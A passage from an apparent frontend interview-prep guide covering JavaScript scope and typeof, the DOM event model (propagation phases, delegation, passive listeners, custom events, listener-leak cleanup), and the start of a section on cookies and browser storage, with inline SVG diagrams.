  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="192.0,172.0 230.0,172.0 230.0,51.0 273.0,51.0"/>
  <path d="M280.0,51.0L273.0,55.0L273.0,47.0Z" fill="var(--accent)"/>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="230.0,95.0 255.0,95.0"/>
  <path d="M262.0,95.0L255.0,99.0L255.0,91.0Z" fill="var(--accent)"/>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="230.0,139.0 247.0,139.0"/>
  <path d="M254.0,139.0L247.0,143.0L247.0,135.0Z" fill="var(--accent)"/>
  <text x="200" y="231" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">First match wins, from the inside out.</text>
  <text x="200" y="248" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Nesting in the source decides this, not who calls whom.</text>
</svg>
```

Scope kinds: **global**, **function** (`var`, params), **block** (`let`/`const`/`class` inside `{}`), and **module**. Closures (Q1) are exactly this scope chain being *kept alive* after the outer function returns. The distinction to nail in an interview: lexical scope is fixed at author time (unlike `this`, which is dynamic at call time) — nesting in the source, not the call stack, decides what a variable can see.

### Q16. What does `typeof` return for the various types, and where does it lie?

`typeof` returns a string naming the operand's type; it's the safe way to test a variable that might be undeclared (it never throws for undeclared names — except in the TDZ, Q8).

```javascript
typeof undefined     // 'undefined'
typeof true          // 'boolean'
typeof 42            // 'number'
typeof 42n           // 'bigint'
typeof 'hi'          // 'string'
typeof Symbol()      // 'symbol'
typeof function(){}  // 'function'
typeof {}            // 'object'
typeof []            // 'object'   ← arrays are objects
typeof null          // 'object'   ← the famous historical bug
```

Two well-known "lies": **`typeof null === 'object'`** (a bug preserved since JS's first release for backward compatibility — use `x === null` to test for null), and **`typeof []`/`typeof {}` are both `'object'`** (distinguish with `Array.isArray(x)`). Functions are the one callable object `typeof` singles out as `'function'`. For precise type/class checks beyond `typeof`, reach for `Array.isArray`, `instanceof`, or `Object.prototype.toString.call(x)` (which yields e.g. `'[object Date]'`).
## The DOM Event Model

### Summary

**What this topic covers**

How events actually flow through the DOM tree and how to handle them without leaking memory or tanking scroll performance. Three concern areas: (1) **propagation** — the three phases (capture → target → bubble) and how a single click reaches every ancestor in a deterministic order; (2) **registration** — `addEventListener` and its options (`capture`, `once`, `passive`), plus the controls a handler has over propagation and default behaviour (`preventDefault`, `stopPropagation`, `stopImmediatePropagation`); and (3) **patterns** — event delegation (one listener on a parent instead of N on children), custom events for decoupled component communication, and the lifecycle discipline of removing listeners so detached nodes can be garbage-collected. The 16 questions here move from "what bubbles" warm-ups to senior scenarios like diagnosing a `passive`-listener scroll jank or a listener-leak in a re-rendering list. Frameworks' synthetic-event systems (React) are covered only as a wrapper over this same model.

**Mental model**

An event is not delivered to one element — it travels a **path**. When you click a `<button>` deep in the tree, the browser computes the path from `document` down to the button (the target) and back up. It then dispatches the event in three phases along that path: **capturing** (root → target), **at target**, and **bubbling** (target → root). Every `addEventListener` you registered along that path fires, in phase order, unless someone stops it. This is why delegation works: a listener on a shared ancestor sees events from all its descendants because the event bubbles up through it. Think of the DOM as a series of nested boxes and the event as a pebble dropped through them and bounced back — handlers can be attached to the walls on the way down (capture) or the way up (bubble). Most handlers you write are bubble-phase because that's the default. The other half of the model is **control**: `preventDefault` cancels the browser's built-in reaction (following a link, submitting a form) but does NOT stop propagation; `stopPropagation` halts the journey but does NOT cancel the default. They're orthogonal.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 294" role="img" aria-label="A click travels down through document, ul and li to the button in the capture phase, then bubbles back up through the same ancestors" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="15" text-anchor="middle">A click travels a path</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="10" y="42" width="380" height="206" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="24" y="61" text-anchor="start">document</text>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="40" y="72" width="320" height="156" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="54" y="91" text-anchor="start">ul</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="70" y="102" width="260" height="104" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="84" y="121" text-anchor="start">li</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="140" y="144" width="120" height="44" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="162.6" text-anchor="middle">button</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="177.6" text-anchor="middle">event.target</text>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="160,52 160,134"/>
  <path fill="currentColor" fill-opacity=".8" d="M160,142L155.5,134L164.5,134Z"/>
  <polyline stroke="var(--accent)" stroke-width="2.4" fill="none" points="240,142 240,56"/>
  <path fill="var(--accent)" d="M240,48L244.5,56L235.5,56Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="152" y="91" text-anchor="end">1. capture</text>
  <text fill="var(--accent)" font-size="12.5" font-weight="600" x="248" y="130" text-anchor="start">3. bubble</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="202" text-anchor="middle">2. target</text>
  <circle fill="var(--accent)" cx="240" cy="86" r="4.5"/>
  <text fill="var(--accent)" font-size="12.5" font-weight="600" x="250" y="90" text-anchor="start">one listener</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="268" text-anchor="middle">A listener on the ul hears a click on any child.</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="283" text-anchor="middle">currentTarget is the ul; target is the button.</text>
</svg>
```

**Key terms**

- **Capturing phase** — event travels from the root down to the target; listeners opt in with `{ capture: true }`.
- **Target phase** — the event reaches `event.target`, the element actually interacted with.
- **Bubbling phase** — event travels back up from target to root; the default phase for listeners.
- **`event.target` vs `event.currentTarget`** — `target` is where it originated; `currentTarget` is the element whose listener is currently running (the one you attached to).
- **Event delegation** — attaching one listener to a common ancestor and using `event.target` to handle events from many descendants.
- **`passive: true`** — promises the handler won't call `preventDefault`, letting the browser scroll without waiting for JS; critical for `touchmove`/`wheel` scroll perf.
- **`once: true`** — auto-removes the listener after it fires a single time.
- **`preventDefault()`** — cancels the browser's default action; does not stop propagation.
- **`stopPropagation()`** — stops the event travelling further along the path; other listeners on the same element still run.
- **`stopImmediatePropagation()`** — stops propagation AND prevents other listeners on the same element from running.
- **`CustomEvent`** — a developer-defined event carrying arbitrary data via `detail`, dispatched with `dispatchEvent`.
- **Synthetic event** — a framework-normalised wrapper (e.g. React's `SyntheticEvent`) over the native event, pooled/delegated for cross-browser consistency.

**Why interviewers ask this**

The event model separates people who copy `onClick` handlers from people who understand what the browser is doing. Junior signal: knows clicks "bubble," attaches a listener, done. Senior signal: reaches for delegation when rendering a 1,000-row table (one listener, not a thousand), knows why `stopPropagation` in a component can silently break a parent's outside-click handler, knows that a non-`passive` `touchmove` listener forces the browser to wait for JS before scrolling and causes jank, and knows that forgotten listeners on detached nodes are a classic memory leak. It's also a proxy for framework literacy — being able to explain that React attaches one delegated listener at the root and hands you a pooled synthetic event shows you understand what your framework abstracts.

**Common confusions**

- "`preventDefault` and `stopPropagation` do the same thing" — no. One cancels the default action, the other stops the event travelling. You often want one without the other.
- "`event.target` is the element I attached the listener to" — that's `currentTarget`. `target` is where the event originated, which in delegation is a descendant.
- "Events only bubble" — they capture first, then bubble. Some events (`focus`, `blur`, `scroll`, `mouseenter`) don't bubble at all; use the capturing/`focusin`/delegation-aware variants.
- "`passive` makes events faster" — it doesn't speed the handler; it lets the browser start scrolling immediately instead of blocking on JS that might call `preventDefault`.
- "Delegation needs a library" — it's just one native listener plus `event.target.closest()`.

**What follows from this topic**

Listener leaks connect directly to the runtime-performance and memory-leak material (detached DOM nodes retained by live listeners). Passive listeners tie into the reflow/scroll-jank discussion in web performance. Custom events and delegation underpin Web Components and framework rendering. And the "one delegated listener at the document root" pattern is exactly what React's synthetic event system industrialises — so this topic is the vanilla foundation under your framework's event handling.

### Q1. What are the three phases of DOM event propagation?

When an event fires, the browser computes the path from the document root to the target and dispatches in three phases:

```
                  │  1. CAPTURE (root → target)
   document       ▼
     └─ <body>
          └─ <div>          2. TARGET (at the element)
               └─ <button>  ◄── event.target
          ▲
          │  3. BUBBLE (target → root)
```

1. **Capturing** — from `document` down to the target. Listeners only participate if registered with `{ capture: true }`.
2. **Target** — the event reaches `event.target`.
3. **Bubbling** — back up from target to `document`. This is the **default** phase; `element.addEventListener('click', fn)` fires here.

Most handlers are bubble-phase, which is exactly what makes event delegation possible — a parent sees events that started on its children.

### Q2. What's the difference between `event.target` and `event.currentTarget`?

- **`event.target`** — the element where the event *originated* (what the user actually clicked).
- **`event.currentTarget`** — the element whose listener is *currently executing* (the one you called `addEventListener` on). Same as `this` in a non-arrow handler.

They differ precisely when the listener is on an ancestor:

```javascript
list.addEventListener('click', (e) => {
  console.log(e.currentTarget); // always <ul id="list">
  console.log(e.target);        // the <li> or <button> actually clicked
});
```

This is the whole basis of delegation: `currentTarget` is your fixed listener host, `target` tells you which descendant triggered it.

### Q3. What is event delegation and why does it scale better than per-element listeners?

Delegation means attaching **one** listener to a common ancestor and dispatching based on `event.target`, instead of one listener per child.

```javascript
// Instead of N listeners:
document.querySelectorAll('.row').forEach(r =>
  r.addEventListener('click', handle));

// One listener, delegated:
table.addEventListener('click', (e) => {
  const row = e.target.closest('.row');
  if (!row) return;              // clicked outside any row
  handle(row.dataset.id);
});
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 262" role="img" aria-label="A click on a button in a row bubbles to the table, whose single listener finds the row" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Event delegation: one listener, many rows</text>
  <rect x="14" y="30" width="224" height="180" rx="6" fill="currentColor" fill-opacity="0.12" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="26" y="49" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">table</text>
  <rect x="28" y="58" width="150" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="38" y="77" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">.row</text>
  <rect x="28" y="94" width="150" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="38" y="113" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">.row</text>
  <rect x="118" y="98" width="52" height="22" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="144.0" y="113.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">click</text>
  <rect x="28" y="130" width="150" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="38" y="149" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">.row</text>
  <rect x="28" y="166" width="150" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="38" y="185" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">.row added later</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="170.0,109.0 208.0,109.0 208.0,47.0 255.0,47.0"/>
  <path d="M262.0,47.0L255.0,51.0L255.0,43.0Z" fill="var(--accent)"/>
  <rect x="262" y="32" width="126" height="30" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="325.0" y="51.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">one listener</text>
  <text x="250" y="92" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">e.target: what</text>
  <text x="250" y="108" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">was clicked</text>
  <text x="250" y="134" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">closest('.row'):</text>
  <text x="250" y="150" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">the row to handle</text>
  <text x="250" y="186" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">no new listener</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="246.0,182.0 185.0,182.0"/>
  <path d="M178.0,182.0L185.0,178.0L185.0,186.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="200" y="237" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">The click bubbles from the row up to the table.</text>
  <text x="200" y="254" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">One listener covers every row, now and later.</text>
</svg>
```

Why it scales:

- **Memory** — one listener object instead of thousands.
- **Dynamic content** — rows added later are handled automatically; no need to re-bind on every render or DOM insertion.
- **Setup cost** — no loop attaching listeners at mount.

The trade-off: it relies on bubbling, so it doesn't work directly for non-bubbling events (`focus`, `blur` — use `focusin`/`focusout` or capture), and you must guard with `closest()` to ignore clicks that miss your targets.

### Q4. Explain `stopPropagation` vs `preventDefault` vs `stopImmediatePropagation`.

They're orthogonal controls:

- **`preventDefault()`** — cancels the browser's *default action* (following a link, submitting a form, checking a checkbox). Propagation continues normally.
- **`stopPropagation()`** — stops the event travelling further along the path. Other listeners *on the same element* still run. The default action still happens.
- **`stopImmediatePropagation()`** — stops propagation AND prevents any *other listeners on the same element* from firing.

```javascript
form.addEventListener('submit', (e) => {
  e.preventDefault();   // don't reload the page...
  // ...but the submit event still bubbles to ancestors
});
```

Common bug: calling `stopPropagation()` inside a component to "contain" a click, which then silently breaks a parent's document-level outside-click handler. Prefer checking `event.target` over stopping propagation when you can.

### Q5. What does the `passive` option do and how does it affect scroll performance?

`{ passive: true }` promises the browser your handler will **not** call `preventDefault()`. That's a big deal for `wheel`, `touchstart`, and `touchmove`.

Without it, the browser can't start scrolling until your JS runs, because your handler *might* cancel the scroll. On a busy main thread that stalls the scroll and produces jank. With `passive`, the browser scrolls immediately on the compositor and runs your handler in parallel.

```javascript
el.addEventListener('touchmove', onMove, { passive: true });
```

Modern browsers already default `passive: true` for `touchstart`/`touchmove`/`wheel` on `document`, `window`, and `body`. If you genuinely need to block scroll (e.g. a custom gesture), you must register non-passive and call `preventDefault` — and accept the perf cost. Calling `preventDefault` inside a passive listener is ignored (with a console warning).

### Q6. What's the difference between `mouseenter`/`mouseleave` and `mouseover`/`mouseout`?

- **`mouseover`/`mouseout`** — fire every time the pointer crosses into or out of a child element too, and they **bubble**. Moving between children of a hovered element fires repeated events.
- **`mouseenter`/`mouseleave`** — fire only when the pointer enters/leaves the bound element as a whole, ignore child boundaries, and do **not** bubble.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 254" role="img" aria-label="A pointer crossing a card and its child fires mouseover on the card three times and mouseenter once" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">mouseover repeats, mouseenter does not</text>
  <rect x="110" y="36" width="220" height="78" rx="6" fill="currentColor" fill-opacity="0.12" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="122" y="54" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">card (has the listener)</text>
  <rect x="170" y="66" width="80" height="36" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="210" y="80" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">child</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="20.0,92.0 373.0,92.0"/>
  <path d="M380.0,92.0L373.0,96.0L373.0,88.0Z" fill="var(--accent)"/>
  <text x="14" y="82" text-anchor="start" font-size="11.5" fill="var(--accent)">pointer</text>
  <text x="14" y="156" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">mouseover</text>
  <text x="14" y="194" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">mouseenter</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" stroke-dasharray="5 4" points="110.0,122.0 110.0,138.0"/>
  <circle cx="110" cy="152" r="10" fill="currentColor" fill-opacity="0.1" stroke="currentColor" stroke-opacity=".6" stroke-width="1.4"/>
  <text x="110" y="156.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">1</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" stroke-dasharray="5 4" points="170.0,122.0 170.0,138.0"/>
  <circle cx="170" cy="152" r="10" fill="currentColor" fill-opacity="0.1" stroke="currentColor" stroke-opacity=".6" stroke-width="1.4"/>
  <text x="170" y="156.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">2</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" stroke-dasharray="5 4" points="250.0,122.0 250.0,138.0"/>
  <circle cx="250" cy="152" r="10" fill="currentColor" fill-opacity="0.1" stroke="currentColor" stroke-opacity=".6" stroke-width="1.4"/>
  <text x="250" y="156.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">3</text>
  <circle cx="110" cy="190" r="10" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.4"/>
  <text x="110" y="194.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">1</text>
  <text x="388" y="156" text-anchor="end" font-size="10.5" fill="currentColor" fill-opacity=".85">enters card, child, card</text>
  <text x="388" y="194" text-anchor="end" font-size="10.5" fill="currentColor" fill-opacity=".85">enters the card as a whole</text>
  <text x="200" y="229" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">mouseover also fires for the child and bubbles to the card.</text>
  <text x="200" y="246" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">mouseenter ignores child boundaries and does not bubble.</text>
</svg>
```

For a simple "am I hovering this card" you want `mouseenter`/`mouseleave` — no re-firing as the cursor moves over inner content. For delegation you're forced to use `mouseover`/`mouseout` (since enter/leave don't bubble) and filter with `event.target`/`relatedTarget`.

### Q7. How do you create and dispatch a custom event, and when is that useful?

```javascript
// Dispatch, carrying data in `detail`
const evt = new CustomEvent('cart:add', {
  detail: { sku: 'abc-123', qty: 2 },
  bubbles: true,     // so ancestors can listen via delegation
});
cartButton.dispatchEvent(evt);

// Listen anywhere up the tree
document.addEventListener('cart:add', (e) => {
  console.log(e.detail.sku, e.detail.qty);
});
```

Useful for **decoupled communication**: a low-level component announces "something happened" without knowing who listens. It's the DOM-native version of a pub/sub bus and underpins Web Components, which emit custom events as their public API. Set `bubbles: true` if you want ancestors/delegation to catch it; add `composed: true` to cross shadow-DOM boundaries.

### Q8. What are synthetic events and why do frameworks use them?

A **synthetic event** is a framework's normalised wrapper over the native browser event. React is the canonical example: rather than attaching listeners to each DOM node, React attaches a small number of **delegated** listeners at the root container and, when a native event fires, constructs a `SyntheticEvent` and routes it through your component tree following React's own bubbling model.

Why: (1) **cross-browser consistency** — one normalised shape regardless of engine quirks; (2) **performance** — root-level delegation instead of thousands of native listeners; (3) **integration** — event handling participates in the framework's batching/rendering. Practical gotchas: `e.stopPropagation()` on a synthetic event stops it in React's tree but the *native* event may still propagate; and mixing native `addEventListener` with synthetic handlers can produce surprising ordering. Understanding this topic is what lets you reason about those edge cases.

### Q9. Spot the memory leak: a component adds a `resize` listener but never removes it.

```javascript
function mountWidget() {
  const state = { data: hugeArray };      // large closure
  function onResize() { render(state); }
  window.addEventListener('resize', onResize);
  // ...widget later removed from the DOM, but no cleanup
}
```

The leak: `window` holds a reference to `onResize`, which closes over `state` (and its `hugeArray`). Even after the widget's DOM is removed, the listener keeps the closure — and everything it captures — alive forever. Repeated mounts stack up listeners and retained heap.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 236" role="img" aria-label="The window keeps the resize handler, which keeps the state and its huge array, after the widget has gone" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">The listener outlives the widget</text>
  <rect x="14" y="38" width="84" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="56.0" y="59.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">window</text>
  <rect x="154" y="38" width="84" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="196.0" y="59.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">onResize</text>
  <rect x="302" y="38" width="84" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="344.0" y="59.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">state</text>
  <rect x="302" y="116" width="84" height="34" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="344.0" y="137.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">hugeArray</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="98.0,55.0 147.0,55.0"/>
  <path d="M154.0,55.0L147.0,59.0L147.0,51.0Z" fill="var(--accent)"/>
  <text x="126" y="90" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">listener list</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="238.0,55.0 295.0,55.0"/>
  <path d="M302.0,55.0L295.0,59.0L295.0,51.0Z" fill="var(--accent)"/>
  <text x="270" y="90" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">closure</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="344.0,72.0 344.0,109.0"/>
  <path d="M344.0,116.0L340.0,109.0L348.0,109.0Z" fill="var(--accent)"/>
  <rect x="14" y="116" width="150" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="89.0" y="137.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">widget's DOM: gone</text>
  <text x="292" y="137" text-anchor="end" font-size="11.5" fill="var(--accent)">still reachable</text>
  <text x="200" y="178" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Every mount without a cleanup adds another chain like this.</text>
  <text x="200" y="211" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">removeEventListener, or abort() on a signal,</text>
  <text x="200" y="228" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">cuts the first arrow and the rest can be collected.</text>
</svg>
```

Fix — always pair add with remove:

```javascript
function mountWidget() {
  const onResize = () => render(state);
  window.addEventListener('resize', onResize);
  return () => window.removeEventListener('resize', onResize); // cleanup
}
```

Note `removeEventListener` needs the **same function reference** — an inline arrow can't be removed. Modern alternative: pass an `AbortController` signal and call `controller.abort()` to remove all listeners at once. This is why React's `useEffect` returns a cleanup function.

### Q10. How does `AbortController` simplify listener cleanup?

Pass a signal to `addEventListener` and abort it to remove every listener registered with that signal in one call — no need to keep individual function references:

```javascript
const ctrl = new AbortController();
el.addEventListener('click', onClick, { signal: ctrl.signal });
window.addEventListener('resize', onResize, { signal: ctrl.signal });
document.addEventListener('keydown', onKey, { signal: ctrl.signal });

// Later — one call removes all three:
ctrl.abort();
```

The same controller also cancels a `fetch`, so a component teardown can abort in-flight requests and detach listeners together. It's the cleanest cleanup primitive for anything with a lifecycle.

### Q11. Why doesn't `focus` bubble, and how do you delegate focus events?

`focus` and `blur` do **not** bubble — historically because focus is a single-element concern. That breaks naive delegation (a listener on a parent won't hear a child's `focus`).

Two fixes:

1. **`focusin`/`focusout`** — the bubbling variants. Register these on the ancestor.
2. **Capture phase** — `parent.addEventListener('focus', fn, { capture: true })` sees focus events on the way down, since capture runs regardless of bubbling.

```javascript
form.addEventListener('focusin', (e) => {
  e.target.closest('.field')?.classList.add('active');
});
```

### Q12. In what order do capture and bubble listeners on the same path fire?

Along the path root → target → root:

1. All **capture** listeners, root down to target.
2. At the target, its **capture** listeners fire first, then its bubble listeners, each group in **registration order** (older browsers ignored the capture flag there).
3. All **bubble** listeners, target up to root.

```javascript
document.body.addEventListener('click', () => log('body capture'), true);
document.body.addEventListener('click', () => log('body bubble'));
btn.addEventListener('click', () => log('btn'));
// Click btn → "body capture", "btn", "body bubble"
```

So a capture listener on an ancestor is the earliest hook you have — useful for global gatekeeping (e.g. intercepting clicks before any component handles them).

### Q13. How would you implement a one-time initialization on first user interaction?

Use `{ once: true }` — the listener auto-removes after firing once, so no manual cleanup:

```javascript
document.addEventListener('pointerdown', initAudio, { once: true });
```

Common for unlocking audio/video autoplay (which requires a user gesture) or lazy-initialising something expensive on first interaction. Before `once` existed you had to remove the listener from inside itself, which required a named reference. Combine with `passive` where relevant: `{ once: true, passive: true }`.

### Q14. Why is calling `preventDefault` on a passive listener ignored?

Because `passive: true` is a *promise* to the browser that you won't cancel the default action — the browser relies on that promise to start scrolling without waiting for your JS. If it then let you call `preventDefault`, the guarantee would be meaningless. So the call is a no-op and you get a console warning.

The lesson: choose intent up front. Need to block the default (custom swipe, pinch-zoom prevention)? Register **non-passive** and accept the main-thread dependency. Just observing (analytics, parallax)? Register **passive** and keep scrolling smooth.

### Q15. What is `event.stopImmediatePropagation` good for that `stopPropagation` isn't?

`stopPropagation` still lets *other listeners on the same element* run; `stopImmediatePropagation` also blocks those.

```javascript
btn.addEventListener('click', (e) => { e.stopImmediatePropagation(); A(); });
btn.addEventListener('click', () => B()); // never runs
```

Realistic use: a validation or rate-limit guard registered first on an element that must veto later handlers on that same element (e.g. a "disabled while submitting" gate) — not just ancestors. It's a sharp tool; overusing it makes handler ordering load-bearing and fragile.

### Q16. A list re-renders and clicks stop working / fire twice. What's likely wrong, and how does delegation fix it?

Two classic causes:

- **Clicks stop working** — you re-rendered the list by replacing innerHTML, which destroyed the old nodes *and* their attached listeners. New nodes have none.
- **Clicks fire twice** — you re-ran your "attach listeners" code on re-render without removing the old ones, stacking duplicate listeners on surviving nodes.

Delegation eliminates both. One listener on the stable parent survives any child re-render, and because it's a single listener you never double-bind:

```javascript
list.addEventListener('click', (e) => {
  const item = e.target.closest('[data-id]');
  if (item) select(item.dataset.id);
});
// Re-render list.innerHTML freely — the parent listener persists.
```

This is exactly why frameworks delegate at the root rather than binding per element.

## Cookies, Sessions & Web Storage

### Summary

**What this topic covers**

Where the browser keeps state and how to pick the right store for a given job — the security and performance trade-offs, not just the APIs. Three concern areas: (1) **cookies** — their attributes (`HttpOnly`, `Secure`, `SameSite`, `Domain`/`Path`, `Expires`/`Max-Age`), the ~4KB limit, and the fact that they're attached to *every matching request*, which has real performance and security consequences; (2) **sessions & auth** — the classic server-side session (an opaque session id in a cookie) versus stateless tokens (JWT), and where each stores what; and (3) **client storage** — `localStorage` vs `sessionStorage` vs cookies vs IndexedDB vs the Cache API, compared on persistence, size, sync/async, scope, whether they're sent to the server, and their XSS exposure. The 16 questions run from "cookie vs localStorage" warm-ups to senior calls like "where do you store an auth token and why" and "why is this cookie bloating every request." This is the topic that connects storage choices to the browser security model.

**Mental model**

Group browser storage by two axes: **is it sent to the server automatically, and can JavaScript read it?** Cookies are the only store the browser attaches to outgoing requests on its own — that's their superpower (the server sees them without JS) and their tax (they ride on *every* matching request, including images and API calls, and they're a CSRF vector). `HttpOnly` cookies are invisible to JS, which is exactly why they're the safe home for session ids and tokens: an XSS payload can't read them. Everything else — `localStorage`, `sessionStorage`, IndexedDB, Cache API — is **client-only** (never auto-sent) and **JS-readable** (so anything XSS can steal it). Within that group, choose by size and shape: small key-value strings → `localStorage`/`sessionStorage`; large structured data or blobs → IndexedDB; HTTP responses for offline → Cache API. The single most important decision this model drives: **never put anything an attacker could weaponise (session tokens) in JS-readable storage** — put it in an `HttpOnly`, `Secure`, `SameSite` cookie.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 301" role="img" aria-label="A two by two of browser storage: sent to the server automatically or not, readable by JavaScript or not; HttpOnly cookies are sent but unreadable" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="15" text-anchor="middle">Two questions place every store</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="158" y="50" text-anchor="middle">JS can read it</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="312" y="50" text-anchor="middle">JS cannot read it</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="10" y="96" text-anchor="start">Sent on</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="10" y="111" text-anchor="start">every</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="10" y="126" text-anchor="start">matching</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="10" y="141" text-anchor="start">request</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="10" y="196" text-anchor="start">Never</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="10" y="211" text-anchor="start">sent by</text>
